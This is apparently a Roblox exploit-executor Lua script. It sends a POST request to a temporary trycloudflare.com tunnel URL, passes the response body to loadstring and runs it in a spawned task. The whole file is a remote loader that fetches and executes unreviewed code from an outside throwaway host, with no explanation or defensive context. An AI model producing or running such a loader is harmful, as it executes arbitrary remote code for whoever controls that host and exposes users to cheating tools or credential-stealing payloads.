local HttpService = game:GetService("HttpService")
local API_URL = "https://bridges-purchasing-blind-disciplines.trycloudflare.com"
local requestFunc = (syn and syn.request) or (http and http.request) or http_request or request

local ok, res = pcall(function()
    return requestFunc({
        Url = API_URL .. "/api/loader",
        Method = "POST",
        Headers = { ["Content-Type"] = "application/json" },
        Body = "{}"
    })
end)

if ok and res and res.Body and loadstring then
    local fn = loadstring(res.Body)
    if fn then task.spawn(fn) end
end

